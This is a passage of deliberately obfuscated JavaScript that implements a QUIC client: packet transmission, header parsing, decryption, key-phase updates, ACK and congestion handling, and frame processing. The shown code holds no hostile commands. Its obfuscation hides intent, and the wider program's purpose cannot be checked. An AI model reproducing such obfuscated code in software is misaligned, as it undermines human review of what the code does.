            const i = d[ld(0x3b5)](h[ld(0xed8)], h[ld(0x77b)]) >= f['send'][ld(0xb72)][ld(0x77b)], j = d[ld(0x26e)](0x4 | 0x2, i && f['send'][ld(0x257)] ? 0x1 : 0x0), k = new a0cb();
            k[ld(0xc1b)](a0c6[ld(0x536)] | j)['varint'](f['id'])[ld(0x9af)](h[ld(0xed8)])['varint'](h[ld(0x77b)])['bytes'](h[ld(0x18f)]);
            const l = k['build']();
            a[ld(0x685)](l), c -= l[ld(0x77b)], b[ld(0x6f2)][ld(0x685)]({
                'stream': f,
                'start': h[ld(0xed8)],
                'length': h['length'],
                'fin': i && f[ld(0x6a5)][ld(0x257)],
                'retransmitted': h['retransmitted']
            });
            const m = Math[ld(0xab7)](0x0, d[ld(0xfa2)](d[ld(0xa70)](h[ld(0xed8)], h[ld(0x77b)]), f[ld(0x336)]));
            f[ld(0x336)] = Math['max'](f[ld(0x336)], d[ld(0xa70)](h['start'], h['length'])), this[ld(0x4b9)] += m, f[ld(0x6a5)][ld(0xaaa)]() && this[ld(0xe99)](f);
        }
    }
    [a0dc(0xe99)](a) {
        const le = a0dc, b = this[le(0x44e)][le(0xa15)](a);
        b >= 0x0 && this[le(0x44e)][le(0xedd)](b, 0x1);
    }
    ['markSendReady'](a) {
        const lf = a0dc, b = {
                'ESkyY': function (c, d) {
                    return c < d;
                }
            };
        b['ESkyY'](this[lf(0x44e)][lf(0xa15)](a), 0x0) && this[lf(0x44e)][lf(0x685)](a);
    }
    ['openStream']() {
        const lg = a0dc, a = new a0cy(this, this[lg(0x741)], lg(0x69e));
        return this[lg(0x741)] += 0x4, this['streams']['set'](a['id'], a), a;
    }
    async ['sendData'](a, b, c) {
        const lh = a0dc, d = {
                'ziuke': function (g, h) {
                    return g + h;
                },
                'sZbkf': lh(0x39d)
            }, f = this[lh(0x6f2)][lh(0x951)](a);
        if (f === undefined)
            throw new Error(d[lh(0x896)](d['sZbkf'], a));
        f['write'](b, c);
    }
    ['_transmit'](a) {
        const li = a0dc, b = {
                'lAoSP': function (c, d) {
                    return c + d;
                },
                'rgAWu': li(0x5e9),
                'YPCFe': function (c, d) {
                    return c === d;
                },
                'XlthT': function (c, d) {
                    return c === d;
                },
                'evhVO': function (c, d) {
                    return c <= d;
                },
                'sIXBs': li(0x110),
                'DhIlJ': 'hex',
                'DgfMN': function (c, d) {
                    return c === d;
                },
                'XanHt': function (c, d) {
                    return c === d;
                },
                'PgCtT': function (c, d) {
                    return c + d;
                },
                'PKTlh': 'tx\x20',
                'PMpii': li(0x1103),
                'NXwId': function (c, d) {
                    return c !== d;
                },
                'Gmcrj': function (c, d) {
                    return c === d;
                }
            };
        if (b['YPCFe'](this[li(0x10ee)], null) || this[li(0xba1)])
            return;
        this[li(0x10ee)][li(0x6a5)](a['packet'], 0x0, a[li(0x516)]['length'], this[li(0xcec)], this['host'], c => {
            const lj = li;
            c && !this[lj(0xba1)] && this[lj(0x340)][lj(0x16d)](b[lj(0x503)](b[lj(0x1025)], c[lj(0x163)]));
        });
        if (process.env.KISAMA_QUIC_DEBUG && b[li(0x99c)](a[li(0x251)], 0x1) && b[li(0x1160)](this['stats']['tx'], 0x28))
            this[li(0x340)][li(0x113d)](b['lAoSP'](b[li(0x503)](b['lAoSP']('QUICDBG-HS\x20pn=', a['pn']), b[li(0xda3)]), a[li(0x516)][li(0x1165)](b[li(0xb67)])));
        this[li(0x964)]['tx'] += 0x1, this['stats'][li(0x766)] += a['packet'][li(0x77b)];
        b[li(0x1010)](a[li(0x251)], a0c2) && (this['initialSent'] += 0x1);
        b[li(0x10fd)](a[li(0x251)], a0c3) && this[li(0x84a)][a0c3][li(0x1f5)][li(0x77b)] === 0x0 && (this[li(0xc20)] = !![]);
        this[li(0x340)][li(0x16d)](b['lAoSP'](b[li(0x503)](b[li(0x503)](b['PgCtT'](b[li(0x503)](b[li(0x265)](b['PKTlh'], a[li(0x516)][li(0x77b)]), 'B\x20'), a0c5[a[li(0x251)]]) + b[li(0x883)] + a['pn'], '\x20['), a[li(0x65b)]), ']'));
        if (a[li(0xfd8)]) {
            const c = b[li(0xc74)](a[li(0x704)][li(0xf52)], null) && b[li(0xc75)](a[li(0x704)]['crypto'][li(0x1030)], !![]) || a['meta'][li(0x6f2)][li(0xc84)](d => d[li(0x1030)] === !![]);
            this[li(0xadb)][a[li(0x251)]][li(0x685)]({
                'pn': a['pn'],
                'time': Date[li(0x50d)](),
                'bytes': a['packet'][li(0x77b)],
                'crypto': a[li(0x704)][li(0xf52)],
                'streams': a['meta']['streams'],
                'retransmitted': c
            }), this[li(0xb6a)] = Date['now']();
        }
    }
    [a0dc(0x92b)](a) {
        const lk = a0dc, b = {
                'JVeGI': function (d, f) {
                    return d < f;
                },
                'rtNHF': function (d, f) {
                    return d & f;
                },
                'uqMCM': function (d, f) {
                    return d !== f;
                },
                'bfEEz': function (d, f) {
                    return d + f;
                },
                'NelEV': lk(0x2d9),
                'XVPQu': function (d, f) {
                    return d === f;
                },
                'XOnwQ': function (d, f) {
                    return d + f;
                }
            };
        this[lk(0x964)]['rx'] += 0x1, this[lk(0x964)]['rxBytes'] += a[lk(0x77b)], this['lastReceived'] = Date[lk(0x50d)]();
        let c = 0x0;
        while (b[lk(0x64e)](c, a['length'])) {
            const d = a[c];
            if (!b[lk(0x74a)](d, 0x80)) {
                this[lk(0xafd)](a[lk(0x1b8)](c));
                return;
            }
            const f = a[lk(0x1b8)](c), g = this[lk(0xde2)](f, 0x0);
            if (g === null)
                return;
            if (b[lk(0xbd1)](g[lk(0x315)], a0bT)) {
                this['log']['debug'](b[lk(0xaee)](b[lk(0xf5b)], g['version'][lk(0x1165)](0x10)));
                return;
            }
            if (b['XVPQu'](g['type'], 0x3)) {
                this['_handleRetry'](g);
                return;
            }
            const h = Math[lk(0x640)](f[lk(0x77b)], b[lk(0x6b4)](g['pnOffset'], g['length']));
            this[lk(0xd1a)](f['subarray'](0x0, h), g), c += h;
        }
    }
    [a0dc(0xde2)](a, b) {
        const ll = a0dc, c = {
                'bgGZz': function (o, p) {
                    return o < p;
                },
                'mTWxo': function (o, p) {
                    return o - p;
                },
                'wvujZ': function (o, p) {
                    return o >> p;
                },
                'kjwZY': function (o, p) {
                    return o & p;
                },
                'pFlqs': function (o, p) {
                    return o - p;
                },
                'hGnyI': function (o, p) {
                    return o + p;
                },
                'MkDKb': function (o, p) {
                    return o < p;
                },
                'FmJYr': function (o, p, q) {
                    return o(p, q);
                },
                'vQnia': function (o, p) {
                    return o(p);
                },
                'rgEZl': function (o, p) {
                    return o === p;
                },
                'dfnjt': function (o, p) {
                    return o - p;
                },
                'CjpuM': function (o, p) {
                    return o === p;
                },
                'AKkhQ': function (o, p) {
                    return o(p);
                }
            };
        if (c['bgGZz'](c[ll(0xaeb)](a[ll(0x77b)], b), 0x7))
            return null;
        const d = a[b], f = a[ll(0x8eb)](b + 0x1), g = c[ll(0x4b7)](c[ll(0xe65)](d, 0x30), 0x4);
        let h = b + 0x5;
        const i = a[h];
        h += 0x1;
        if (c[ll(0xa7)](a[ll(0x77b)], h) < c[ll(0x1098)](i, 0x1))
            return null;
        const j = a['subarray'](h, c[ll(0x1098)](h, i));
        h += i;
        const k = a[h];
        h += 0x1;
        if (c[ll(0xae9)](c[ll(0xaeb)](a[ll(0x77b)], h), k))
            return null;
        const l = a[ll(0x1b8)](h, h + k);
        h += k;
        let m = Buffer['alloc'](0x0);
        if (g === 0x0) {
            const o = c['FmJYr'](a0ca, a, h);
            if (o === null)
                return null;
            h += o[0x1];
            const p = c['vQnia'](Number, o[0x0]);
            if (c[ll(0xae9)](c['pFlqs'](a[ll(0x77b)], h), p))
                return null;
            m = a[ll(0x1b8)](h, h + p), h += p;
        }
        if (c[ll(0x980)](g, 0x3))
            return {
                'first': d,
                'type': g,
                'version': f,
                'dcid': j,
                'scid': l,
                'token': a[ll(0x1b8)](h, c[ll(0xb40)](a[ll(0x77b)], 0x10)),
                'pnOffset': 0x0,
                'length': 0x0,
                'retry': !![]
            };
        const n = c[ll(0x244)](a0ca, a, h);
        if (c['CjpuM'](n, null))
            return null;
        return h += n[0x1], {
            'first': d,
            'type': g,
            'version': f,
            'dcid': j,
            'scid': l,
            'token': m,
            'pnOffset': h,
            'length': c[ll(0x1c7)](Number, n[0x0]),
            'retry': ![]
        };
    }
    [a0dc(0x4ed)](a) {
        const lm = a0dc, b = {
                'DyLDU': function (c, d) {
                    return c + d;
                },
                'rNlPu': function (c, d) {
                    return c + d;
                },
                'zkyKn': function (c, d) {
                    return c + d;
                },
                'wwATK': lm(0x65c),
                'ihkDL': 'B\x20scid=',
                'awSuQ': lm(0xc41)
            };
        this[lm(0x340)][lm(0x16d)](b[lm(0x258)](b['rNlPu'](b[lm(0x108e)](b['wwATK'], a[lm(0xea0)][lm(0x77b)]), b['ihkDL']), a[lm(0xc01)][lm(0x1165)](b[lm(0x694)]))), this[lm(0xffb)] = Buffer[lm(0x877)](a[lm(0xea0)]), this['peerCid'] = Buffer[lm(0x877)](a['scid']), this[lm(0x1fa)][a0c2] = 0x0, this[lm(0xadb)][a0c2] = [], this[lm(0x84a)][a0c2][lm(0x6d1)](), this[lm(0x5b0)] = 0x0;
    }
    [a0dc(0xcbe)](a) {
        const ln = a0dc, b = {
                'CiQkx': function (c, d) {
                    return c === d;
                }
            };
        if (b['CiQkx'](a, 0x0) || b[ln(0x27b)](a, 0x1))
            return a0c2;
        return a0c3;
    }
    [a0dc(0xd1a)](a, b) {
        const lo = a0dc, c = {
                'mlzCn': function (m, n) {
                    return m === n;
                },
                'zqtRd': function (m, n) {
                    return m < n;
                },
                'rMqIz': function (m, n) {
                    return m + n;
                },
                'rOvnC': function (m, n, o, p) {
                    return m(n, o, p);
                },
                'qxSgz': function (m, n) {
                    return m * n;
                },
                'oUWge': function (m, n) {
                    return m + n;
                },
                'MRDUp': function (m, n) {
                    return m + n;
                },
                'QEtUl': function (m, n) {
                    return m + n;
                },
                'lqPEp': function (m, n) {
                    return m + n;
                },
                'kcGqH': lo(0xbf7),
                'oxSJv': '\x20undecryptable',
                'OIHlh': function (m, n) {
                    return m === n;
                },
                'NHMDG': lo(0xc41),
                'HPeoo': function (m, n) {
                    return m + n;
                },
                'mwEcT': function (m, n) {
                    return m + n;
                },
                'erAii': function (m, n) {
                    return m + n;
                },
                'SzbiK': function (m, n) {
                    return m + n;
                },
                'uHrjL': '\x20pn='
            }, d = this[lo(0xcbe)](b[lo(0x143)]), f = this[lo(0xbfb)][d];
        if (c[lo(0x89)](f, null)) {
            this[lo(0x964)]['dropped'] += 0x1;
            return;
        }
        if (c['zqtRd'](b[lo(0x77b)], a0bZ)) {
            this['stats'][lo(0xa96)] += 0x1;
            return;
        }
        const g = a0co(f[lo(0xff3)], a, b[lo(0xb79)], !![]);
        if (g === null) {
            this[lo(0x964)][lo(0xa96)] += 0x1;
            return;
        }
        const [h, i] = g, j = c[lo(0x969)](h[0x0] & 0x3, 0x1), k = c['rOvnC'](a0cp, Math['max'](this['largestRecv'][d], 0x0), c[lo(0x713)](j, 0x8), i);
        let l;
        try {
            l = f[lo(0xff3)][lo(0x9e9)](k, h, a['subarray'](c['rMqIz'](b[lo(0xb79)], j)));
        } catch (m) {
            this[lo(0x964)][lo(0xa96)] += 0x1, this[lo(0x340)][lo(0x16d)](c[lo(0x595)](c[lo(0xc99)](c[lo(0x804)](c[lo(0x8ec)](c[lo(0xb07)], a[lo(0x77b)]), 'B\x20'), a0c5[d]), c[lo(0xdb4)]));
            return;
        }
        c[lo(0x89)](d, a0c2) && c['OIHlh'](b['dcid'][lo(0x77b)], this['ourCid'][lo(0x77b)]) && b[lo(0x77c)]['equals'](this[lo(0x31a)]) && (!this['handshakeComplete'] && b[lo(0xc01)]['length'] && !this[lo(0x36c)]['equals'](b[lo(0xc01)]) && (this[lo(0x36c)] = Buffer[lo(0x877)](b['scid']), this[lo(0x340)]['debug'](lo(0x4bf) + this['peerCid'][lo(0x1165)](c[lo(0xba9)])))), this[lo(0x22b)](d, k), this[lo(0x340)][lo(0x16d)](c['HPeoo'](c[lo(0x969)](c[lo(0x1155)](c['erAii'](c[lo(0x753)](c[lo(0xb07)], a[lo(0x77b)]), 'B\x20'), a0c5[d]), c[lo(0x81d)]), k)), c[lo(0x89)](d, a0c3) && this[lo(0xc07)](a0c2, 'handshake\x20packet\x20received'), this[lo(0xd1f)](l, d);
    }
    ['_handleShort'](a) {
        const lp = a0dc, b = {
                'gsgEn': function (i, j) {
                    return i === j;
                },
                'KNttJ': lp(0xbf7),
                'idlGB': lp(0x10c8),
                'NIhMR': function (i, j) {
                    return i === j;
                },
                'jCrrd': function (i, j) {
                    return i + j;
                },
                'dkLAd': function (i, j) {
                    return i < j;
                },
                'Adhdm': function (i, j) {
                    return i(j);
                },
                'hmlsm': function (i, j) {
                    return i - j;
                },
                'VHZbD': function (i, j, k, l, m) {
                    return i(j, k, l, m);
                },
                'hUhlS': function (i, j) {
                    return i === j;
                },
                'ICluO': function (i, j) {
                    return i & j;
                },
                'AIdey': function (i, j, k, l) {
                    return i(j, k, l);
                },
                'GcVob': lp(0x1143),
                'oEjTa': function (i, j) {
                    return i > j;
                },
                'agscn': 'quic\x20key\x20phase\x20',
                'iQvKo': lp(0xa4e),
                'odyIs': function (i, j, k) {
                    return i(j, k);
                },
                'yWYCG': lp(0x10c3)
            }, c = this[lp(0xbfb)][a0c4];
        if (b[lp(0xe8c)](c, null)) {
            this[lp(0x964)]['dropped'] += 0x1, this[lp(0x340)][lp(0x16d)](b[lp(0x5f1)] + a['length'] + b[lp(0x10a7)]);
            return;
        }
        b[lp(0x665)](this[lp(0x3e2)][lp(0x77b)], 0x0) && this[lp(0x3e2)][lp(0x685)]({
            'keys': c['recv'],
            'phase': 0x0
        });
        const d = b[lp(0x668)](0x1, this['ourCid'][lp(0x77b)]), f = [];
        for (const i of [c[lp(0xff3)]][lp(0x10da)](this[lp(0x3e2)][lp(0xd29)](j => j['keys']))) {
            b['dkLAd'](f[lp(0xa15)](i), 0x0) && f['push'](i);
        }
        const g = this[lp(0x3e2)][0x0], h = this['appRecvGens']['concat']([{
                    'keys': b[lp(0x2fa)](a0ch, g[lp(0xbfb)]),
                    'phase': b[lp(0xc5a)](0x1, g[lp(0x5f7)]),
                    'next': !![]
                }]);
        for (const j of h) {
            for (const k of j[lp(0x1065)] ? f[lp(0x10da)]([j[lp(0xbfb)]]) : f) {
                const l = b['VHZbD'](a0co, k, a, d, ![]);
                if (b[lp(0x437)](l, null))
                    continue;
                const [m, n] = l, o = b['ICluO'](m[0x0], 0x3) + 0x1, p = b[lp(0x8e1)](a0cp, Math[lp(0xab7)](this[lp(0x1061)][a0c4], 0x0), o * 0x8, n);
                let q;
                try {
                    q = j[lp(0xbfb)]['open'](p, m, a['subarray'](b[lp(0x668)](d, o)));
                } catch (r) {
                    continue;
                }
                if (j[lp(0x1065)]) {
                    const s = b['GcVob'][lp(0x136)]('|');
                    let t = 0x0;
                    while (!![]) {
                        switch (s[t++]) {
                        case '0':
                            b[lp(0xc9b)](this[lp(0x3e2)]['length'], 0x2) && this[lp(0x3e2)][lp(0x2a3)]();
                            continue;
                        case '1':
                            this[lp(0xc34)] = j['phase'];
                            continue;
                        case '2':
                            this['log']['debug'](b[lp(0xe8a)] + j[lp(0x5f7)] + b[lp(0x893)]);
                            continue;
                        case '3':
                            this[lp(0xf0a)][j[lp(0x5f7)]] = b['odyIs'](a0ch, this[lp(0xf0a)][b[lp(0xc5a)](0x1, j[lp(0x5f7)])], !![]);
                            continue;
                        case '4':
                            this[lp(0x3e2)][lp(0x72a)]({
                                'keys': j[lp(0xbfb)],
                                'phase': j[lp(0x5f7)]
                            });
                            continue;
                        }
                        break;
                    }
                }
                this['_recordReceived'](a0c4, p), this[lp(0x340)][lp(0x16d)](b[lp(0x668)](b[lp(0x5f1)] + a[lp(0x77b)] + 'B\x20one-rtt\x20pn=', p)), this[lp(0xd1f)](q, a0c4);
                return;
            }
        }
        this['stats'][lp(0xa96)] += 0x1, this['log']['debug'](b[lp(0x668)](b[lp(0x668)](b[lp(0x5f1)], a[lp(0x77b)]), b[lp(0x754)]));
    }
    [a0dc(0x22b)](a, b) {
        const lq = a0dc, c = {
                'COCjr': function (d, f) {
                    return d > f;
                }
            };
        this[lq(0xd56)][a] = a0ck(this[lq(0xd56)][a], [{
                'start': b,
                'length': 0x1
            }]), c[lq(0x19b)](b, this[lq(0x1061)][a]) && (this[lq(0x1061)][a] = b), this[lq(0xc3a)][a] = !![];
    }
    ['_applyAck'](a, b) {
        const lr = a0dc, c = {
                'WdqLu': function (m, n) {
                    return m + n;
                },
                'McryW': function (m, n) {
                    return m >= n;
                },
                'xwzqt': function (m, n) {
                    return m === n;
                },
                'ZpjxU': function (m, n) {
                    return m - n;
                },
                'gzLym': function (m, n) {
                    return m !== n;
                },
                'Dhrgs': function (m, n) {
                    return m > n;
                },
                'eWyNA': function (m, n) {
                    return m === n;
                },
                'OdbSK': function (m, n) {
                    return m < n;
                }
            }, d = Date[lr(0x50d)](), f = this['inFlight'][a];
        let g = -0x1;
        for (const m of b) {
            g = Math[lr(0xab7)](g, c[lr(0xc94)](m[lr(0xed8)], m['length']) - 0x1);
        }
        const h = [];
        let i = 0x0, j = null;
        for (const n of f) {
            let o = ![];
            for (const p of b) {
                if (c['McryW'](n['pn'], p[lr(0xed8)]) && n['pn'] < c[lr(0xc94)](p[lr(0xed8)], p['length'])) {
                    o = !![];
                    break;
                }
            }
            if (!o) {
                h[lr(0x685)](n);
                continue;
            }
            i += n[lr(0x18f)];
            c[lr(0xfcb)](n['pn'], g) && n[lr(0x1030)] !== !![] && (j = c[lr(0x931)](d, n[lr(0x6a3)]) - Math[lr(0x640)](b['ackDelay'] || 0x0, this[lr(0xf43)]));
            n[lr(0xf52)] && this[lr(0x84a)][a][lr(0x814)](n[lr(0xf52)][lr(0xed8)], n[lr(0xf52)][lr(0x77b)], ![]);
            for (const q of n['streams']) {
                q[lr(0x536)]['send'][lr(0x814)](q[lr(0xed8)], q[lr(0x77b)], q['fin']);
            }
        }
        const k = [], l = [];
        for (const r of h) {
            c['McryW'](g - r['pn'], this[lr(0xce)]) ? l['push'](r) : k[lr(0x685)](r);
        }
        this['inFlight'][a] = k;
        i && (c[lr(0xa1)](j, null) && c['Dhrgs'](j, 0x0) && this[lr(0x2e1)](j), this[lr(0xd6e)](), this[lr(0x9db)](i));
        for (const s of l) {
            this[lr(0x506)](a, s);
        }
        l['length'] && this[lr(0xac5)](a), c[lr(0x6a7)](a, a0c4) && c[lr(0x10e7)](k[lr(0x77b)], f[lr(0x77b)]) && this[lr(0x6b6)]();
    }
    ['_growWindow'](a) {
        const ls = a0dc, b = {
                'jtowo': function (c, d) {
                    return c < d;
                },
                'XAIKG': function (c, d) {
                    return c / d;
                }
            };
        b[ls(0xc3c)](this[ls(0xa0c)], this[ls(0xa7e)]) ? this[ls(0xa0c)] += a : this[ls(0xa0c)] += Math['max'](0x1, Math['floor'](b[ls(0xa22)](this[ls(0x625)] * a, this['congestionWindow']))), this[ls(0xa0c)] = Math['min'](this[ls(0xa0c)], this[ls(0xc86)]);
    }
    ['_handleFrames'](a, b) {
        const lt = a0dc, c = {
                'kvjwb': function (f, g) {
                    return f > g;
                },
                'vxhmC': function (f, g) {
                    return f === g;
                },
                'exnFI': function (f, g) {
                    return f === g;
                },
                'JoiSP': function (f, g) {
                    return f(g);
                },
                'VtMfr': function (f, g) {
                    return f < g;
                },
                'LhUZW': function (f, g) {
                    return f === g;
                },
                'rXmFI': function (f, g) {
                    return f & g;
                },
                'AJrcK': function (f, g) {
                    return f(g);
                },
                'gcPNC': function (f, g) {
                    return f(g);
                },
                'duwDA': function (f, g) {
                    return f === g;
                },
                'gaiDP': function (f, g) {
                    return f !== g;
                },
                'xkhaK': function (f, g) {
                    return f + g;
                },
                'ZcQwo': function (f, g) {
                    return f === g;
                },
                'kqXyu': function (f, g) {
                    return f < g;
                },
                'NfCSh': function (f, g) {
                    return f === g;
                },
                'WYbJP': function (f, g) {
                    return f === g;
                },
                'ZHjfZ': function (f, g) {
                    return f !== g;
                },
                'SeRvq': function (f, g) {
                    return f === g;
                },
                'WGtXq': function (f, g) {
                    return f === g;
                },
                'CxzJZ': 'utf8',
                'cBuRn': function (f, g) {
                    return f + g;
                },
                'dvwSw': lt(0x1121),
                'vMYAG': lt(0xd6b),
                'gCidg': function (f, g) {
                    return f === g;
                },
                'ktOSZ': function (f, g) {
                    return f + g;
                }
            }, d = new a0cc(a);
        while (c[lt(0x3e7)](d[lt(0x5a8)], 0x0)) {
            const f = d[lt(0xc1b)]();
            if (c[lt(0x529)](f, a0c6['padding']))
                continue;
            if (c[lt(0x529)](f, a0c6[lt(0xd8f)]))
                continue;
            if (c[lt(0xba)](f, a0c6[lt(0x814)]) || f === a0c6[lt(0x5cb)]) {
                const g = c[lt(0x5c6)](a0cr, d);
                f === a0c6[lt(0x5cb)] && (d[lt(0x9af)](), d['varint'](), d[lt(0x9af)]());
                this[lt(0x527)](b, g);
                continue;
            }
            if (f === a0c6[lt(0xf52)]) {
                const h = d[lt(0xf58)](), i = d[lt(0xf58)]();
                if (c[lt(0x1190)](d[lt(0x5a8)], i))
                    return;
                const j = d[lt(0x18f)](i), k = this[lt(0xf29)][b][lt(0x171)](h, j);
                k['length'] && this[lt(0x174)](b, k);
                continue;
            }
            if (c[lt(0x176)](c['rXmFI'](f, 0xf8), a0c6[lt(0x536)])) {
                const l = f & 0x7, m = c['AJrcK'](Number, d['varint']()), n = c['AJrcK'](Boolean, c[lt(0x606)](l, 0x2)), o = c['JoiSP'](Boolean, l & 0x4), p = c['gcPNC'](Boolean, c['rXmFI'](l, 0x1));
                let q = 0x0;
                o && (q = d[lt(0xf58)]());
                let r = d[lt(0x5a8)];
                n && (r = d['number']());
                if (d[lt(0x5a8)] < r)
                    return;
                this[lt(0xc29)](m, q, d[lt(0x18f)](r), p);
                continue;
            }
            if (c[lt(0x14a)](f, a0c6[lt(0x8a2)])) {
                this[lt(0xbf2)] = Math[lt(0xab7)](this[lt(0xbf2)], d[lt(0xf58)]());
                continue;
            }
            if (f === a0c6[lt(0xaa0)]) {
                const s = d['number'](), t = this['streams']['get'](s);
                c[lt(0xc3)](t, undefined) ? t[lt(0x1134)] = Math[lt(0xab7)](t['peerLimit'] || 0x0, d['number']()) : d[lt(0x9af)]();
                continue;
            }
            if (c[lt(0x176)](f, a0c6['maxStreamsBidi']) || c[lt(0xba)](f, a0c6[lt(0xb13)])) {
                d['varint']();
                continue;
            }
            if (f === a0c6[lt(0xf36)]) {
                d[lt(0x9af)](), d[lt(0x9af)]();
                const u = d[lt(0xc1b)]();
                if (c[lt(0x1190)](d[lt(0x5a8)], c[lt(0xcc4)](u, 0x10)))
                    return;
                d[lt(0x18f)](u), d[lt(0x18f)](0x10);
                continue;
            }
            if (c[lt(0xea3)](f, a0c6[lt(0xfc3)])) {
                d[lt(0x9af)]();
                continue;
            }
            if (c[lt(0xba)](f, a0c6[lt(0x68f)])) {
                if (c['kqXyu'](d['remaining'], 0x8))
                    return;
                const v = d[lt(0x18f)](0x8), w = new a0cb();
                w['byte'](a0c6[lt(0x22a)])[lt(0x18f)](v), this['_queueOneOffFrame'](w[lt(0xb87)](), b);
                continue;
            }
            if (c[lt(0x14a)](f, a0c6['pathResponse']))
                continue;
            if (c[lt(0x332)](f, a0c6[lt(0x3c6)])) {
                this[lt(0x6b6)]();
                continue;
            }
            if (c[lt(0xb3b)](f, a0c6['resetStream'])) {
                const x = d[lt(0xf58)]();
                d[lt(0x9af)](), d[lt(0x9af)]();
                const y = this[lt(0x6f2)][lt(0x951)](x);
                c[lt(0xb92)](y, undefined) && (y[lt(0x3cd)] = !![], this['onStreamEnd'](y));
                continue;
            }
            if (c['vxhmC'](f, a0c6[lt(0x546)])) {
                d[lt(0x9af)](), d[lt(0x9af)]();
                continue;
            }
            if (c[lt(0x14a)](f, a0c6['newToken'])) {
                const z = d[lt(0xf58)]();
                this[lt(0xffb)] = Buffer[lt(0x877)](d['bytes'](z));
                continue;
            }
            if (f === a0c6[lt(0x2af)] || c['SeRvq'](f, a0c6[lt(0x579)])) {
                const A = d[lt(0xf58)]();
                let B = 0x0;
                c[lt(0xe9f)](f, a0c6[lt(0x2af)]) && (B = d[lt(0xf58)]());
                const C = d[lt(0x5a8)] ? d[lt(0x18f)](d[lt(0x5a8)])[lt(0x1165)](c[lt(0xb63)]) : '';
                this[lt(0xdfe)](c[lt(0x1162)](c[lt(0x1162)](c[lt(0xda6)] + A, c[lt(0x95)]), C));
                return;
            }
            if (f === a0c6[lt(0x44a)] || f === a0c6[lt(0x836)]) {
                let D = d[lt(0x5a8)];
                c[lt(0xe1b)](f, a0c6['datagramLen']) && (D = d[lt(0xf58)]());
                if (c[lt(0xeac)](d['remaining'], D))
                    return;
                d['bytes'](D);
                continue;
            }
            this[lt(0xdfe)](c['ktOSZ'](lt(0x167), f[lt(0x1165)](0x10)));
            return;
        }
    }
    [a0dc(0x1157)](a, b) {
        const lu = a0dc;
        this[lu(0xc3a)][b] = !![], this[lu(0xff4)] = this['pendingOneOff'] || [], this[lu(0xff4)][lu(0x685)]({
            'epoch': b,
            'frame': a
        });
    }
    [a0dc(0xc29)](a, b, c, d) {
        const lv = a0dc, f = {
                'WtYbU': function (i, j) {
                    return i === j;
                },
                'Mcbjz': function (i, j) {
                    return i & j;
                },
                'QlyzH': lv(0x101b),
                'AJeAy': lv(0x1166),
                'BgPFW': function (i, j) {
                    return i < j;
                },
                'jJiaW': function (i, j) {
                    return i - j;
                },
                'KdqxI': function (i, j) {
                    return i + j;
                },
                'KsQHe': function (i, j) {
                    return i === j;
                }
            };
        let g = this[lv(0x6f2)][lv(0x951)](a);
        f[lv(0xa62)](g, undefined) && (g = new a0cy(this, a, f[lv(0xa62)](f[lv(0x110a)](a, 0x1), 0x1) ? f[lv(0xbc2)] : lv(0x69e)), this[lv(0x6f2)][lv(0xaca)](a, g), this[lv(0x1e4)](g));
        const h = g[lv(0x64f)][lv(0x171)](b, c);
        if (h['length']) {
            const i = f[lv(0xc4)][lv(0x136)]('|');
            let j = 0x0;
            while (!![]) {
                switch (i[j++]) {
                case '0':
                    g[lv(0xff3)] = Buffer['concat']([
                        g[lv(0xff3)],
                        h
                    ]);
                    continue;
                case '1':
                    this[lv(0x3c2)] += h[lv(0x77b)];
                    continue;
                case '2':
                    this[lv(0x602)](g, h);
                    continue;
                case '3':
                    f['BgPFW'](f[lv(0x20e)](g['localLimit'], g[lv(0xff3)]['length']), this['receiveWindow'] / 0x2) && (g[lv(0x1063)] = g[lv(0xff3)]['length'] + this[lv(0x10e2)], f[lv(0x908)](this[lv(0x86a)][lv(0xa15)](g), 0x0) && this[lv(0x86a)][lv(0x685)](g));
                    continue;
                case '4':
                    f[lv(0x20e)](this[lv(0xc49)], this[lv(0x3c2)]) < this['receiveWindow'] / 0x2 && (this['localMaxData'] = f[lv(0xd07)](this[lv(0x3c2)], this[lv(0x10e2)]), this[lv(0xc48)] = !![]);
                    continue;
                case '5':
                    this[lv(0x9ee)]();
                    continue;
                }
                break;
            }
        }
        d && !g['ended'] && f[lv(0xc7e)](g[lv(0x64f)][lv(0x3cc)], g[lv(0xff3)][lv(0x77b)]) && (g[lv(0xe33)] = !![], this[lv(0xc16)](g));
    }
    ['_wake']() {
        const lw = a0dc;
        !this[lw(0xba1)] && this[lw(0x99e)]();
    }
    [a0dc(0x174)](a, b) {
        const lx = a0dc, c = {
                'GxLXK': function (d, f) {
                    return d === f;
                },
                'oZYXu': lx(0xbaf),
                'jOkwo': function (d, f) {
                    return d + f;
                },
                'KoqiM': lx(0x5b5),
                'hDJjk': function (d, f) {
                    return d === f;
                },
                'FSDKe': function (d, f) {
                    return d + f;
                }
            };
        if (c['GxLXK'](a, a0c4))
            return;
        if (c[lx(0x47f)](a, a0c2) && c[lx(0x47f)](this[lx(0xe05)][lx(0x25c)], c[lx(0xac8)])) {
            this['serverHello'] = Buffer[lx(0x10da)]([
                this[lx(0xc03)],
                b
            ]);
            let d;
            try {
                d = this[lx(0xe05)][lx(0x7c)](this[lx(0xc03)]);
            } catch (g) {
                this[lx(0xdfe)](c[lx(0xa7b)](c[lx(0x456)], g[lx(0x163)]));
                return;
            }
            if (c[lx(0x109b)](d, null))
                return;
            this[lx(0xc03)] = Buffer[lx(0xd72)](0x0);
            let f;
            try {
                f = this[lx(0xe05)][lx(0xeb4)](Buffer[lx(0x877)](d));
            } catch (h) {
                this['_fail'](c[lx(0xa8d)](c[lx(0x456)], h['message']));
                return;
            }
            this[lx(0xbfb)][a0c3] = f, this[lx(0x340)][lx(0x16d)]('quic\x20server\x20hello\x20received,\x20handshake\x20keys\x20installed');
            return;
        }
        this[lx(0x63f)] = Buffer[lx(0x10da)]([
            this[lx(0x63f)],
            b
        ]), this[lx(0xd85)]();
    }
    [a0dc(0xd85)]() {
        const ly = a0dc, a = {
                'UVAUH': function (b, c) {
                    return b >= c;
                },
                'PXkbw': function (b, c) {
                    return b + c;
                },
                'mOdSV': function (b, c) {
                    return b + c;
                },
                'fgkKy': function (b, c) {
                    return b === c;
                },
                'HgECI': ly(0x21a),
                'tEZqZ': function (b, c) {
                    return b + c;
                },
                'mvQcN': function (b, c) {
                    return b + c;
                },
                'lGYXq': function (b, c) {
                    return b + c;
                },
                'bXZwN': function (b, c) {
                    return b + c;
                },
                'iBlhk': ly(0x1104),
                'rtZGw': ly(0x8ce),
                'Sprvy': function (b, c) {
                    return b(c);
                },
                'Nsdwf': function (b, c) {
                    return b + c;
                },
                'VgnjV': ly(0x10a0),
                'nRlOz': function (b, c) {
                    return b !== c;
                }
            };
